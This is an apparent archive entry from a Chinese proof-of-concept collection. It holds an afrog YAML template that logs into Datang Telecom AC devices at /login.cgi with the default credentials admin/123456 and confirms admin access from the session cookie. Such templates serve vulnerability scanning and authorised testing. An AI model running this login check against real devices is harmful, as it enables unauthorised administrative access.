---
title: 'datang-ac-default-password: Datang AC Default Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: datang
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/datang-ac-default-password.yaml
biupoc_url: https://poc.biu.life/ti/mtSnUVXx5TjMKf4DPJIqSJGlT4EQ5nMiGaAAulKwiAnLLGItBYXkZNH7FdDeLR5aZLNPzd_f4EG6TZKQnLJlvCI
references:
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/Datang_AC_Default_Password.json
- https://cve.imfht.com/poc_detail/de47ad7ca3373a65b4da64c6af75e6614acf527b?lang=en
- https://github.com/emadshanab/Goby_POC10
- https://www.ddosi.org/afrog/
- https://mygit.osfipin.com/release/51966753
- https://github.com/ExpLangcn/FuYao-Go/blob/main/README.md
---

# datang-ac-default-password: Datang AC Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mtSnUVXx5TjMKf4DPJIqSJGlT4EQ5nMiGaAAulKwiAnLLGItBYXkZNH7FdDeLR5aZLNPzd_f4EG6TZKQnLJlvCI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：datang
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

body="大唐电信科技股份公司"

## PoC

```yaml
id: datang-ac-default-password

info:
  name: Datang AC Default Password
  author: B1anda0
  severity: high
  verified: true
  description: |-
    body="大唐电信科技股份公司"
  tags: datang,ac,default-password
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /login.cgi
      body: user=admin&password1=%E8%AF%B7%E8%BE%93%E5%85%A5%E5%AF%86%E7%A0%81&password=123456&Submit=%E7%AB%8B%E5%8D%B3%E7%99%BB%E5%BD%95
    expression: response.status == 200 && response.headers["set-cookie"].contains("ac_userid=admin,ac_passwd=") && response.body.bcontains(b"window.open('index.htm?_")
expression: r0()
```

独立文件：[`pocs/2025/2025_datang-ac-default-password-datang-ac-default-password.yaml`](../../pocs/2025/2025_datang-ac-default-password-datang-ac-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/datang-ac-default-password.yaml
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/Datang_AC_Default_Password.json
- https://cve.imfht.com/poc_detail/de47ad7ca3373a65b4da64c6af75e6614acf527b?lang=en
- https://github.com/emadshanab/Goby_POC10
- https://www.ddosi.org/afrog/
- https://mygit.osfipin.com/release/51966753
- https://github.com/ExpLangcn/FuYao-Go/blob/main/README.md
